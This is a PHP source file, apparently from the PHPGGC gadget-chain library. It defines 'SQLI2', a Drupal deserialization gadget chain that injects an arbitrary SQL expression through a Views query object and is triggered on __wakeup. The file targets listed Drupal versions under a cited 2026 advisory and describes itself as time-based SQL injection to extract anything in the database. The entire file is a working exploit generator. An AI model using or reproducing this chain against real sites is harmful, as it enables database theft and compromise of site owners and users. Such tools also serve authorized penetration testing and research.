<?php

namespace GadgetChain\Drupal;

class SQLI2 extends \PHPGGC\GadgetChain\SqlInjection
{
    public static $version = '>= 9.4.2 < 10.5.9 || >= 10.6.0 < 10.6.7 || >= 11.0.0 < 11.2.11 || >= 11.3.0 < 11.3.7';
    public static $vector = '__wakeup';
    public static $author = 'hsw109';
    public static $information = 'Advisory: https://www.drupal.org/sa-core-2026-002
    Time-based SQLI to directly extract anything in database';

    public function generate(array $parameters)
    {

        $condition = new \Drupal\Core\Database\Query\Condition([
                                '#conjunction' => 'AND',
                                [
                                    'field' => 'uid',
                                    'value' => 1,
                                    'operator' => '=',
                                ],
                            ]);

        $having = new \Drupal\Core\Database\Query\Condition([
                                '#conjunction' => 'AND',
                                [
                                    'field' => 'uid',
                                    'value' => 1,
                                    'operator' => '=',
                                ],
                            ]);
        $having->goBlank();

        $selectObj = new \Drupal\Core\Database\Query\Select(
                            $condition,
                            $having,
                            [
                                'u' => [
                                    'table' => 'users_field_data',
                                    'alias' => 'u',
                                    'all_fields' => true,
                                    'arguments' => [],
                                ]
                            ],
                            [
                                'e' => [
                                    'expression' => $parameters['sql'],
                                    'alias' => 'e',
                                    'arguments' => []
                                ]
                            ]

                    );
        return (
            new \Drupal\views\ViewExecutable(
                new \Drupal\views\Plugin\views\query\Sql(),
                new \Drupal\views\Plugin\views\pager\None(),
                [
                        'query' => $selectObj,
                        'count_query' => $selectObj,
                ]
            )
        );
    }
}
